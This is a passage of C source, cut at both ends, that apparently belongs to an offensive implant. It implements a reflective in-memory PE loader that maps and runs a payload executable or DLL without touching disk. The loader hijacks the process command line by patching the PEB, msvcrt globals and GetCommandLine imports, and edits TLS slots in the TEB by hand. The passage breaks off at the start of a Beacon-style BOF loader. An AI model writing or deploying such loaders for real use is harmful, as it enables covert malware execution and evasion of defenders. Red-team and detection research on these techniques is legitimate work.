                !cstr_rva_ok(base, image_size, (uint32_t)name_off, &sym_name)) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:import symbol name out of bounds in %s\n", dll_name);
                return -1;
            }
            if (hook_cmdline && is_cmdline_host_dll(dll_name)) {
                if (strcmp(sym_name, "GetCommandLineW") == 0) {
                    proc = (FARPROC)(uintptr_t)hook_GetCommandLineW;
                } else if (strcmp(sym_name, "GetCommandLineA") == 0) {
                    proc = (FARPROC)(uintptr_t)hook_GetCommandLineA;
                }
            }
            if (!proc) {
                proc = GetProcAddress(mod, sym_name);
            }
            if (!proc) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:%s!%s\n", dll_name, sym_name);
                return -1;
            }
        }
        iat->u1.Function = (uintptr_t)proc;
        orig_rva += sizeof(IMAGE_THUNK_DATA);
        iat_rva += sizeof(IMAGE_THUNK_DATA);
    }
    return 0;
}

typedef long (*sc_fn_t)(void *, size_t);
typedef BOOL (WINAPI *dll_main_t)(HINSTANCE, DWORD, LPVOID);
typedef int (*exe_entry_t)(void);
typedef long (*export_fn_t)(void);

static int run_pe(uint8_t *payload, uint32_t payload_len, const char *export_name, const char *cmdline, uint32_t sec_flags) {
    init_win_apis();

    if (!range_ok(0, sizeof(IMAGE_DOS_HEADER), payload_len)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:PE smaller than DOS header\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)payload;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        fprintf(stderr, "HLP_ERR:invalid_payload:missing MZ signature\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    if (dos->e_lfanew <= 0) {
        fprintf(stderr, "HLP_ERR:invalid_payload:invalid e_lfanew offset\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    uint64_t nt_off = (uint64_t)(uint32_t)dos->e_lfanew;
    if (!range_ok(nt_off, sizeof(IMAGE_NT_HEADERS), payload_len)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:invalid e_lfanew offset\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    const IMAGE_NT_HEADERS *nt = (const IMAGE_NT_HEADERS *)(payload + (size_t)nt_off);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        fprintf(stderr, "HLP_ERR:invalid_payload:missing PE signature\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    if (nt->FileHeader.Machine != EXPECTED_MACHINE) {
        fprintf(stderr, "HLP_ERR:pe_arch_mismatch:machine=0x%04x expected=0x%04x\n",
                (unsigned)nt->FileHeader.Machine, (unsigned)EXPECTED_MACHINE);
        return HLP_EXIT_ARCH;
    }
    if (nt->OptionalHeader.Magic != EXPECTED_OPT_MAGIC) {
        fprintf(stderr, "HLP_ERR:pe_arch_mismatch:optional header magic=0x%04x\n",
                (unsigned)nt->OptionalHeader.Magic);
        return HLP_EXIT_ARCH;
    }

    WORD opt_size = nt->FileHeader.SizeOfOptionalHeader;
    if (opt_size < offsetof(IMAGE_OPTIONAL_HEADER, DataDirectory)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:SizeOfOptionalHeader too small\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    uint64_t sec_table_off = nt_off + (uint64_t)offsetof(IMAGE_NT_HEADERS, OptionalHeader) + (uint64_t)opt_size;
    uint64_t sec_table_bytes = (uint64_t)nt->FileHeader.NumberOfSections * (uint64_t)sizeof(IMAGE_SECTION_HEADER);
    if (!range_ok(sec_table_off, sec_table_bytes, payload_len)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:section table out of bounds\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }

    DWORD image_size = nt->OptionalHeader.SizeOfImage;
    DWORD headers_size = nt->OptionalHeader.SizeOfHeaders;
    if (image_size == 0 || image_size > 256u * 1024u * 1024u ||
        headers_size == 0 || headers_size > payload_len || headers_size > image_size) {
        fprintf(stderr, "HLP_ERR:invalid_payload:invalid SizeOfImage/SizeOfHeaders\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }

    const IMAGE_SECTION_HEADER *sections = (const IMAGE_SECTION_HEADER *)(payload + (size_t)sec_table_off);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        const IMAGE_SECTION_HEADER *sec = &sections[i];
        DWORD vaddr = sec->VirtualAddress;
        DWORD vsize = sec->Misc.VirtualSize;
        DWORD raw_size = sec->SizeOfRawData;
        DWORD raw_ptr = sec->PointerToRawData;
        if (vsize > 0 && !range_ok((uint64_t)vaddr, (uint64_t)vsize, (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:invalid_payload:section %u VirtualSize out of bounds\n", (unsigned)i);
            return HLP_EXIT_BAD_PAYLOAD;
        }
        if (raw_size > 0) {
            if (!range_ok((uint64_t)raw_ptr, (uint64_t)raw_size, (uint64_t)payload_len)) {
                fprintf(stderr, "HLP_ERR:invalid_payload:section %u raw data out of bounds\n", (unsigned)i);
                return HLP_EXIT_BAD_PAYLOAD;
            }
            if (!range_ok((uint64_t)vaddr, (uint64_t)raw_size, (uint64_t)image_size)) {
                fprintf(stderr, "HLP_ERR:invalid_payload:section %u virtual range out of bounds\n", (unsigned)i);
                return HLP_EXIT_BAD_PAYLOAD;
            }
        }
    }

    int is_dll = (nt->FileHeader.Characteristics & IMAGE_FILE_DLL) != 0;
    DWORD ep_rva = nt->OptionalHeader.AddressOfEntryPoint;
    if (is_dll) {
        if (ep_rva >= image_size) {
            fprintf(stderr, "HLP_ERR:pe_bad_entrypoint:DLL AddressOfEntryPoint out of bounds\n");
            return HLP_EXIT_BAD_PAYLOAD;
        }
    } else {
        if (ep_rva == 0 || ep_rva >= image_size) {
            fprintf(stderr, "HLP_ERR:pe_bad_entrypoint:EXE entry point missing or out of bounds\n");
            return HLP_EXIT_BAD_PAYLOAD;
        }
    }

    uint8_t *base = (uint8_t *)VirtualAlloc(
        (LPVOID)(uintptr_t)nt->OptionalHeader.ImageBase,
        image_size,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE);
    if (!base) {
        base = (uint8_t *)VirtualAlloc(NULL, image_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    }
    if (!base) {
        fprintf(stderr, "HLP_ERR:mem_protect:VirtualAlloc failed err=%lu\n", GetLastError());
        return HLP_EXIT_MEM_PROT;
    }

    memcpy(base, payload, headers_size);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        const IMAGE_SECTION_HEADER *sec = &sections[i];
        if (sec->SizeOfRawData == 0) continue;
        memcpy(base + sec->VirtualAddress, payload + sec->PointerToRawData, sec->SizeOfRawData);
    }

    /* Base relocations */
    uintptr_t delta = (uintptr_t)base - (uintptr_t)nt->OptionalHeader.ImageBase;
    const IMAGE_DATA_DIRECTORY *reloc_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    if (delta != 0) {
        if ((nt->FileHeader.Characteristics & IMAGE_FILE_RELOCS_STRIPPED) != 0) {
            fprintf(stderr, "HLP_ERR:pe_reloc_missing:image rebased but base relocations missing or stripped\n");
            VirtualFree(base, 0, MEM_RELEASE);
            return HLP_EXIT_PE_IMPORT;
        }
        if (reloc_dir && (reloc_dir->VirtualAddress != 0 || reloc_dir->Size != 0)) {
            if (reloc_dir->VirtualAddress == 0 || reloc_dir->Size == 0 ||
                !range_ok((uint64_t)reloc_dir->VirtualAddress, (uint64_t)reloc_dir->Size, (uint64_t)image_size)) {
                fprintf(stderr, "HLP_ERR:pe_reloc_oob:relocation directory out of bounds\n");
                VirtualFree(base, 0, MEM_RELEASE);
                return HLP_EXIT_PE_IMPORT;
            }
            uint64_t processed = 0;
            while (processed < (uint64_t)reloc_dir->Size) {
                if (!range_ok(processed, sizeof(IMAGE_BASE_RELOCATION), (uint64_t)reloc_dir->Size)) {
                    fprintf(stderr, "HLP_ERR:pe_reloc_oob:truncated relocation block header\n");
                    VirtualFree(base, 0, MEM_RELEASE);
                    return HLP_EXIT_PE_IMPORT;
                }
                const IMAGE_BASE_RELOCATION *block =
                    (const IMAGE_BASE_RELOCATION *)(base + reloc_dir->VirtualAddress + (size_t)processed);
                if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
                    ((block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) % sizeof(WORD)) != 0 ||
                    !range_ok(processed, (uint64_t)block->SizeOfBlock, (uint64_t)reloc_dir->Size)) {
                    fprintf(stderr, "HLP_ERR:pe_reloc_oob:invalid relocation block size\n");
                    VirtualFree(base, 0, MEM_RELEASE);
                    return HLP_EXIT_PE_IMPORT;
                }
                DWORD count = (block->SizeOfBlock - (DWORD)sizeof(IMAGE_BASE_RELOCATION)) / (DWORD)sizeof(WORD);
                const WORD *entries = (const WORD *)((const uint8_t *)block + sizeof(IMAGE_BASE_RELOCATION));
                for (DWORD j = 0; j < count; j++) {
                    WORD type = entries[j] >> 12;
                    WORD offset = entries[j] & 0x0FFFu;
                    if (type == IMAGE_REL_BASED_ABSOLUTE) continue;
                    uint64_t rva64 = (uint64_t)block->VirtualAddress + (uint64_t)offset;
                    if (type == IMAGE_REL_BASED_HIGHLOW) {
                        if (!range_ok(rva64, sizeof(uint32_t), (uint64_t)image_size)) {
                            fprintf(stderr, "HLP_ERR:pe_reloc_oob:HIGHLOW relocation RVA out of bounds\n");
                            VirtualFree(base, 0, MEM_RELEASE);
                            return HLP_EXIT_PE_IMPORT;
                        }
                        uint32_t v = 0;
                        memcpy(&v, base + (size_t)rva64, sizeof(v));
                        v += (uint32_t)delta;
                        memcpy(base + (size_t)rva64, &v, sizeof(v));
                    } else if (type == IMAGE_REL_BASED_DIR64) {
                        if (!range_ok(rva64, sizeof(uint64_t), (uint64_t)image_size)) {
                            fprintf(stderr, "HLP_ERR:pe_reloc_oob:DIR64 relocation RVA out of bounds\n");
                            VirtualFree(base, 0, MEM_RELEASE);
                            return HLP_EXIT_PE_IMPORT;
                        }
                        uint64_t v = 0;
                        memcpy(&v, base + (size_t)rva64, sizeof(v));
                        v += (uint64_t)delta;
                        memcpy(base + (size_t)rva64, &v, sizeof(v));
                    } else {
                        fprintf(stderr, "HLP_ERR:pe_reloc_oob:unsupported relocation type %u\n", (unsigned)type);
                        VirtualFree(base, 0, MEM_RELEASE);
                        return HLP_EXIT_PE_IMPORT;
                    }
                }
                processed += (uint64_t)block->SizeOfBlock;
            }
        }
    }

    /* Prepare injected CommandLine (PEB + IAT hook) when cmdline is provided */
    int has_cmdline = (cmdline != NULL && cmdline[0] != '\0');
    hlp_unicode_string_t orig_peb_cmd;
    hlp_unicode_string_t *peb_cmd_slot = NULL;
    int peb_cmd_patched = 0;
    ZeroMemory(&orig_peb_cmd, sizeof(orig_peb_cmd));

    DWORD tls_idx = TLS_OUT_OF_INDEXES;
    void *tls_mem = NULL;
    void **teb_tls_slot_restore = NULL;
    void **teb_tls_new_array = NULL;
    int tls_teb_replaced = 0;
    char **msvcrt_acmdln_ptr = NULL;
    char *orig_msvcrt_acmdln = NULL;
    WCHAR **msvcrt_wcmdln_ptr = NULL;
    WCHAR *orig_msvcrt_wcmdln = NULL;
#if defined(_WIN64)
    PRUNTIME_FUNCTION reg_pdata = NULL;
#endif
    int rc = 0;

    if (has_cmdline) {
        size_t full_a_len = strlen("inmem.exe ") + strlen(cmdline) + 1u;
        g_pe_cmd_a = (char *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, full_a_len);
        if (g_pe_cmd_a) {
            snprintf(g_pe_cmd_a, full_a_len, "inmem.exe %s", cmdline);
            int wchars = 0;
            g_pe_cmd_w = utf8_to_wide(g_pe_cmd_a, &wchars);
            if (g_pe_cmd_w && wchars > 0) {
                uint8_t *teb = get_teb_ptr();
                if (teb) {
#if defined(_WIN64)
                    uint8_t *peb = *(uint8_t **)(teb + 0x60);
                    uint8_t *pp = peb ? *(uint8_t **)(peb + 0x20) : NULL;
                    if (pp) peb_cmd_slot = (hlp_unicode_string_t *)(pp + 0x70);
#else
                    uint8_t *peb = *(uint8_t **)(teb + 0x30);
                    uint8_t *pp = peb ? *(uint8_t **)(peb + 0x10) : NULL;
                    if (pp) peb_cmd_slot = (hlp_unicode_string_t *)(pp + 0x40);
#endif
                    if (peb_cmd_slot) {
                        orig_peb_cmd = *peb_cmd_slot;
                        USHORT byte_len = (USHORT)((wchars - 1) * (int)sizeof(WCHAR));
                        peb_cmd_slot->Buffer = g_pe_cmd_w;
                        peb_cmd_slot->Length = byte_len;
                        peb_cmd_slot->MaximumLength = (USHORT)(byte_len + sizeof(WCHAR));
                        peb_cmd_patched = 1;
                    }
                }
                HMODULE h_msvcrt = GetModuleHandleA("msvcrt.dll");
                if (h_msvcrt) {
                    msvcrt_acmdln_ptr = (char **)(uintptr_t)GetProcAddress(h_msvcrt, "_acmdln");
                    if (msvcrt_acmdln_ptr) {
                        orig_msvcrt_acmdln = *msvcrt_acmdln_ptr;
                        *msvcrt_acmdln_ptr = g_pe_cmd_a;
                    }
                    msvcrt_wcmdln_ptr = (WCHAR **)(uintptr_t)GetProcAddress(h_msvcrt, "_wcmdln");
                    if (msvcrt_wcmdln_ptr) {
                        orig_msvcrt_wcmdln = *msvcrt_wcmdln_ptr;
                        *msvcrt_wcmdln_ptr = g_pe_cmd_w;
                    }
                }
            }
        }
    }

    /* Regular Imports */
    const IMAGE_DATA_DIRECTORY *imp_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (imp_dir && (imp_dir->VirtualAddress != 0 || imp_dir->Size != 0)) {
        if (imp_dir->VirtualAddress == 0 || imp_dir->Size < sizeof(IMAGE_IMPORT_DESCRIPTOR) ||
            !range_ok((uint64_t)imp_dir->VirtualAddress, (uint64_t)imp_dir->Size, (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:pe_import_failed:import directory out of bounds\n");
            goto cleanup_fail_import;
        }
        uint64_t desc_off = 0;
        while (desc_off + sizeof(IMAGE_IMPORT_DESCRIPTOR) <= (uint64_t)imp_dir->Size) {
            uint64_t desc_rva = (uint64_t)imp_dir->VirtualAddress + desc_off;
            if (!range_ok(desc_rva, sizeof(IMAGE_IMPORT_DESCRIPTOR), (uint64_t)image_size)) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:import descriptor out of bounds\n");
                goto cleanup_fail_import;
            }
            const IMAGE_IMPORT_DESCRIPTOR *desc = (const IMAGE_IMPORT_DESCRIPTOR *)(base + (size_t)desc_rva);
            if (desc->Name == 0 && desc->FirstThunk == 0 && desc->OriginalFirstThunk == 0) {
                break;
            }
            if (desc->Name == 0 || desc->FirstThunk == 0) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:malformed import descriptor\n");
                goto cleanup_fail_import;
            }
            const char *dll_name = NULL;
            if (!cstr_rva_ok(base, image_size, desc->Name, &dll_name)) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:import DLL name out of bounds\n");
                goto cleanup_fail_import;
            }
            HMODULE mod = LoadLibraryA(dll_name);
            if (!mod) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:%s (LoadLibraryA err=%lu)\n", dll_name, GetLastError());
                goto cleanup_fail_import;
            }
            uint64_t orig_rva = (uint64_t)(desc->OriginalFirstThunk != 0 ? desc->OriginalFirstThunk : desc->FirstThunk);
            uint64_t iat_rva = (uint64_t)desc->FirstThunk;
            if (resolve_iat_chain(base, image_size, dll_name, mod, orig_rva, iat_rva, has_cmdline) != 0) {
                goto cleanup_fail_import;
            }
            desc_off += sizeof(IMAGE_IMPORT_DESCRIPTOR);
        }
    }

    /* Delay Imports (IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT) */
    const IMAGE_DATA_DIRECTORY *dly_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT);
    if (dly_dir && (dly_dir->VirtualAddress != 0 || dly_dir->Size != 0)) {
        if (dly_dir->VirtualAddress == 0 || dly_dir->Size < sizeof(hlp_delay_descr_t) ||
            !range_ok((uint64_t)dly_dir->VirtualAddress, (uint64_t)dly_dir->Size, (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:pe_import_failed:delay-import directory out of bounds\n");
            goto cleanup_fail_import;
        }
        uint64_t d_off = 0;
        while (d_off + sizeof(hlp_delay_descr_t) <= (uint64_t)dly_dir->Size) {
            const hlp_delay_descr_t *dd = (const hlp_delay_descr_t *)(base + dly_dir->VirtualAddress + (size_t)d_off);
            if (dd->rvaDLLName == 0 && dd->rvaIAT == 0 && dd->rvaINT == 0) {
                break;
            }
            int is_rva = (dd->grAttrs & 1u) != 0u;
            DWORD pref_base32 = (DWORD)(uintptr_t)nt->OptionalHeader.ImageBase;
            DWORD dll_rva = is_rva ? dd->rvaDLLName : (dd->rvaDLLName - pref_base32);
            DWORD iat_rva = is_rva ? dd->rvaIAT : (dd->rvaIAT - pref_base32);
            DWORD int_rva = is_rva ? dd->rvaINT : (dd->rvaINT - pref_base32);
            DWORD hmod_rva = dd->rvaHmod ? (is_rva ? dd->rvaHmod : (dd->rvaHmod - pref_base32)) : 0u;

            const char *dll_name = NULL;
            if (!cstr_rva_ok(base, image_size, dll_rva, &dll_name)) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:delay-import DLL name out of bounds\n");
                goto cleanup_fail_import;
            }
            HMODULE mod = LoadLibraryA(dll_name);
            if (!mod) {
                fprintf(stderr, "HLP_ERR:pe_import_failed:%s (delay LoadLibraryA err=%lu)\n", dll_name, GetLastError());
                goto cleanup_fail_import;
            }
            if (hmod_rva != 0 && range_ok((uint64_t)hmod_rva, sizeof(HMODULE), (uint64_t)image_size)) {
                HMODULE *phmod = (HMODULE *)(base + hmod_rva);
                *phmod = mod;
            }
            if (resolve_iat_chain(base, image_size, dll_name, mod, (uint64_t)int_rva, (uint64_t)iat_rva, has_cmdline) != 0) {
                goto cleanup_fail_import;
            }
            d_off += sizeof(hlp_delay_descr_t);
        }
    }

    /* Static TLS index & memory block allocation BEFORE strict W^X locks sections */
    uint64_t base_va = (uint64_t)(uintptr_t)base;
    uint64_t end_va = base_va + (uint64_t)image_size;
    const IMAGE_TLS_DIRECTORY *tls_struct = NULL;

    const IMAGE_DATA_DIRECTORY *tls_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_TLS);
    if (tls_dir && (tls_dir->VirtualAddress != 0 || tls_dir->Size != 0)) {
        if (tls_dir->VirtualAddress == 0 || tls_dir->Size < sizeof(IMAGE_TLS_DIRECTORY) ||
            !range_ok((uint64_t)tls_dir->VirtualAddress, sizeof(IMAGE_TLS_DIRECTORY), (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:invalid_payload:TLS directory out of bounds\n");
            goto cleanup_fail_bad;
        }
        tls_struct = (const IMAGE_TLS_DIRECTORY *)(base + tls_dir->VirtualAddress);
        if (tls_struct->AddressOfIndex != 0) {
            uint64_t idx_va = (uint64_t)tls_struct->AddressOfIndex;
            if (idx_va < base_va || idx_va + sizeof(DWORD) > end_va) {
                fprintf(stderr, "HLP_ERR:invalid_payload:TLS AddressOfIndex outside image\n");
                goto cleanup_fail_bad;
            }
            tls_idx = TlsAlloc();
            if (tls_idx == TLS_OUT_OF_INDEXES) {
                fprintf(stderr, "HLP_ERR:mem_protect:TlsAlloc failed err=%lu\n", GetLastError());
                goto cleanup_fail_prot;
            }
            memcpy((void *)(uintptr_t)idx_va, &tls_idx, sizeof(DWORD));

            uint64_t raw_start = (uint64_t)tls_struct->StartAddressOfRawData;
            uint64_t raw_end = (uint64_t)tls_struct->EndAddressOfRawData;
            size_t raw_sz = 0;
            if (raw_start != 0 || raw_end != 0) {
                if (raw_start < base_va || raw_end < raw_start || raw_end > end_va) {
                    fprintf(stderr, "HLP_ERR:invalid_payload:TLS raw data range outside image\n");
                    goto cleanup_fail_bad;
                }
                raw_sz = (size_t)(raw_end - raw_start);
            }
            size_t zero_sz = (size_t)tls_struct->SizeOfZeroFill;
            size_t total_tls = raw_sz + zero_sz;
            if (total_tls > 16u * 1024u * 1024u) {
                fprintf(stderr, "HLP_ERR:invalid_payload:TLS block too large\n");
                goto cleanup_fail_bad;
            }
            if (total_tls > 0) {
                tls_mem = VirtualAlloc(NULL, total_tls, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
                if (!tls_mem) {
                    fprintf(stderr, "HLP_ERR:mem_protect:TLS VirtualAlloc failed err=%lu\n", GetLastError());
                    goto cleanup_fail_prot;
                }
                if (raw_sz > 0) {
                    memcpy(tls_mem, (const void *)(uintptr_t)raw_start, raw_sz);
                }
            }

            uint8_t *teb = get_teb_ptr();
            if (teb) {
#if defined(_WIN64)
                void ***teb_ptr_loc = (void ***)(teb + 0x58);
#else
                void ***teb_ptr_loc = (void ***)(teb + 0x2C);
#endif
                void **cur_arr = *teb_ptr_loc;
                SIZE_T cur_bytes = cur_arr ? HeapSize(GetProcessHeap(), 0, cur_arr) : (SIZE_T)-1;
                size_t cur_slots = (cur_bytes != (SIZE_T)-1) ? (size_t)(cur_bytes / sizeof(void *)) : 0u;
                if (cur_arr && (size_t)tls_idx < cur_slots) {
                    cur_arr[tls_idx] = tls_mem;
                } else {
                    size_t new_slots = (size_t)tls_idx + 16u;
                    if (cur_slots > new_slots) new_slots = cur_slots;
                    teb_tls_new_array = (void **)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, new_slots * sizeof(void *));
                    if (!teb_tls_new_array) {
                        fprintf(stderr, "HLP_ERR:mem_protect:TLS TEB array alloc failed\n");
                        goto cleanup_fail_prot;
                    }
                    if (cur_arr && cur_slots > 0) {
                        memcpy(teb_tls_new_array, cur_arr, cur_slots * sizeof(void *));
                    }
                    teb_tls_new_array[tls_idx] = tls_mem;
                    teb_tls_slot_restore = cur_arr;
                    *teb_ptr_loc = teb_tls_new_array;
                    tls_teb_replaced = 1;
                }
            }
        }
    }

    /* Strict W^X per-section VirtualProtect */
    int strict_wx = (sec_flags & HLP_SEC_ALLOW_RWX) == 0u;
    int wx_degraded = 0;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        const IMAGE_SECTION_HEADER *sec = &sections[i];
        DWORD vsize = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        if (vsize == 0 || !range_ok((uint64_t)sec->VirtualAddress, (uint64_t)vsize, (uint64_t)image_size)) continue;
        DWORD old_prot = 0;
        DWORD prot = section_protect(sec->Characteristics, strict_wx, &wx_degraded);
        if (!VirtualProtect(base + sec->VirtualAddress, vsize, prot, &old_prot)) {
            fprintf(stderr, "HLP_ERR:mem_protect:section %u VirtualProtect failed err=%lu\n", (unsigned)i, GetLastError());
            goto cleanup_fail_prot;
        }
    }
    if (wx_degraded) {
        fprintf(stderr, "HLP_META:wx_degraded=1\n");
    }
    FlushInstructionCache(GetCurrentProcess(), base, image_size);

    /* x64 .pdata exception table registration */
#if defined(_WIN64)
    const IMAGE_DATA_DIRECTORY *exc_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_EXCEPTION);
    if (exc_dir && exc_dir->VirtualAddress != 0 && exc_dir->Size >= sizeof(RUNTIME_FUNCTION)) {
        if (!range_ok((uint64_t)exc_dir->VirtualAddress, (uint64_t)exc_dir->Size, (uint64_t)image_size)) {
            fprintf(stderr, "HLP_ERR:invalid_payload:exception directory out of bounds\n");
            goto cleanup_fail_bad;
        }
        if (g_api.RtlAddFunctionTable) {
            PRUNTIME_FUNCTION rf = (PRUNTIME_FUNCTION)(base + exc_dir->VirtualAddress);
            DWORD rf_count = exc_dir->Size / (DWORD)sizeof(RUNTIME_FUNCTION);
            if (g_api.RtlAddFunctionTable(rf, rf_count, (DWORD64)(uintptr_t)base)) {
                reg_pdata = rf;
            }
        }
    }
#endif

    /* Run TLS callbacks after protections and exception tables are active */
    if (tls_struct && tls_struct->AddressOfCallBacks != 0) {
        uint64_t cb_arr_va = (uint64_t)tls_struct->AddressOfCallBacks;
        if (cb_arr_va < base_va || cb_arr_va >= end_va) {
            fprintf(stderr, "HLP_ERR:invalid_payload:TLS AddressOfCallBacks outside image\n");
            goto cleanup_fail_bad_post_pdata;
        }
        uint64_t cb_off = cb_arr_va - base_va;
        while (1) {
            if (!range_ok(cb_off, sizeof(PIMAGE_TLS_CALLBACK), (uint64_t)image_size)) {
                fprintf(stderr, "HLP_ERR:invalid_payload:TLS callback array out of bounds\n");
                goto cleanup_fail_bad_post_pdata;
            }
            PIMAGE_TLS_CALLBACK fn = NULL;
            memcpy(&fn, base + (size_t)cb_off, sizeof(fn));
            if (!fn) {
                break;
            }
            uint64_t fn_va = (uint64_t)(uintptr_t)fn;
            if (fn_va < base_va || fn_va >= end_va) {
                fprintf(stderr, "HLP_ERR:invalid_payload:TLS callback target outside image\n");
                goto cleanup_fail_bad_post_pdata;
            }
            fn((PVOID)base, DLL_PROCESS_ATTACH, NULL);
            cb_off += sizeof(PIMAGE_TLS_CALLBACK);
        }
    }

    fflush(stdout);
    fflush(stderr);

    if (is_dll) {
        if (ep_rva != 0) {
            dll_main_t dll_main = (dll_main_t)(uintptr_t)(base + ep_rva);
            if (!dll_main((HINSTANCE)base, DLL_PROCESS_ATTACH, NULL)) {
                fprintf(stderr, "HLP_ERR:pe_entry_failed:DllMain returned FALSE\n");
                rc = HLP_EXIT_PE_IMPORT;
                goto cleanup_done;
            }
        }
        if (export_name && export_name[0] != '\0') {
            const IMAGE_DATA_DIRECTORY *exp_dir = get_data_dir(nt, IMAGE_DIRECTORY_ENTRY_EXPORT);
            FARPROC fn = NULL;
            const char *err_code = NULL;
            const char *err_msg = NULL;
            int erc = resolve_export_by_name(base, image_size, exp_dir, export_name, &fn, &err_code, &err_msg);
            if (erc != 0 || !fn) {
                fprintf(stderr, "HLP_ERR:%s:%s\n",
                        err_code ? err_code : "pe_export_not_found",
                        err_msg ? err_msg : export_name);
                rc = (erc == -2) ? HLP_EXIT_BAD_PAYLOAD : HLP_EXIT_PE_IMPORT;
                goto cleanup_done;
            }
            export_fn_t exp_fn = (export_fn_t)(uintptr_t)fn;
            rc = (int)(exp_fn() & 0xffL);
        }
    } else {
        exe_entry_t entry = (exe_entry_t)(uintptr_t)(base + ep_rva);
        rc = entry();
    }

    fflush(stdout);
    fflush(stderr);

cleanup_done:
#if defined(_WIN64)
    if (reg_pdata && g_api.RtlDeleteFunctionTable) {
        (void)g_api.RtlDeleteFunctionTable(reg_pdata);
    }
#endif
    if (tls_teb_replaced) {
        uint8_t *teb = get_teb_ptr();
        if (teb) {
#if defined(_WIN64)
            void ***teb_ptr_loc = (void ***)(teb + 0x58);
#else
            void ***teb_ptr_loc = (void ***)(teb + 0x2C);
#endif
            *teb_ptr_loc = teb_tls_slot_restore;
        }
    }
    if (teb_tls_new_array) HeapFree(GetProcessHeap(), 0, teb_tls_new_array);
    if (tls_mem) VirtualFree(tls_mem, 0, MEM_RELEASE);
    if (tls_idx != TLS_OUT_OF_INDEXES) TlsFree(tls_idx);
    if (peb_cmd_patched && peb_cmd_slot) {
        *peb_cmd_slot = orig_peb_cmd;
    }
    if (msvcrt_acmdln_ptr) *msvcrt_acmdln_ptr = orig_msvcrt_acmdln;
    if (msvcrt_wcmdln_ptr) *msvcrt_wcmdln_ptr = orig_msvcrt_wcmdln;
    if (g_pe_cmd_w) { HeapFree(GetProcessHeap(), 0, g_pe_cmd_w); g_pe_cmd_w = NULL; }
    if (g_pe_cmd_a) { HeapFree(GetProcessHeap(), 0, g_pe_cmd_a); g_pe_cmd_a = NULL; }
    VirtualFree(base, 0, MEM_RELEASE);
    return rc;

cleanup_fail_bad_post_pdata:
#if defined(_WIN64)
    if (reg_pdata && g_api.RtlDeleteFunctionTable) {
        (void)g_api.RtlDeleteFunctionTable(reg_pdata);
    }
#endif
cleanup_fail_bad:
    rc = HLP_EXIT_BAD_PAYLOAD;
    goto cleanup_common_fail;
cleanup_fail_prot:
    rc = HLP_EXIT_MEM_PROT;
    goto cleanup_common_fail;
cleanup_fail_import:
    rc = HLP_EXIT_PE_IMPORT;
cleanup_common_fail:
    if (tls_teb_replaced) {
        uint8_t *teb = get_teb_ptr();
        if (teb) {
#if defined(_WIN64)
            void ***teb_ptr_loc = (void ***)(teb + 0x58);
#else
            void ***teb_ptr_loc = (void ***)(teb + 0x2C);
#endif
            *teb_ptr_loc = teb_tls_slot_restore;
        }
    }
    if (teb_tls_new_array) HeapFree(GetProcessHeap(), 0, teb_tls_new_array);
    if (tls_mem) VirtualFree(tls_mem, 0, MEM_RELEASE);
    if (tls_idx != TLS_OUT_OF_INDEXES) TlsFree(tls_idx);
    if (peb_cmd_patched && peb_cmd_slot) {
        *peb_cmd_slot = orig_peb_cmd;
    }
    if (msvcrt_acmdln_ptr) *msvcrt_acmdln_ptr = orig_msvcrt_acmdln;
    if (msvcrt_wcmdln_ptr) *msvcrt_wcmdln_ptr = orig_msvcrt_wcmdln;
    if (g_pe_cmd_w) { HeapFree(GetProcessHeap(), 0, g_pe_cmd_w); g_pe_cmd_w = NULL; }
    if (g_pe_cmd_a) { HeapFree(GetProcessHeap(), 0, g_pe_cmd_a); g_pe_cmd_a = NULL; }
    VirtualFree(base, 0, MEM_RELEASE);
    return rc;
}

/* ---------- COFF / BOF Loader (HLP_MODE_BOF = 4) ---------- */

typedef struct {
    char *original;
    char *buffer;
    int length;
    int size;
} beacon_datap_t;

typedef struct {
    char *original;
    char *buffer;
    int length;
    int size;
} beacon_formatp_t;

static struct {
    char *buf;
    size_t len;
    size_t cap;
} g_bof_out;

static struct {
    char *key;
    void *val;
} g_bof_kv[64];

static void bof_out_append(const char *data, int len) {
    if (!data || len <= 0) return;
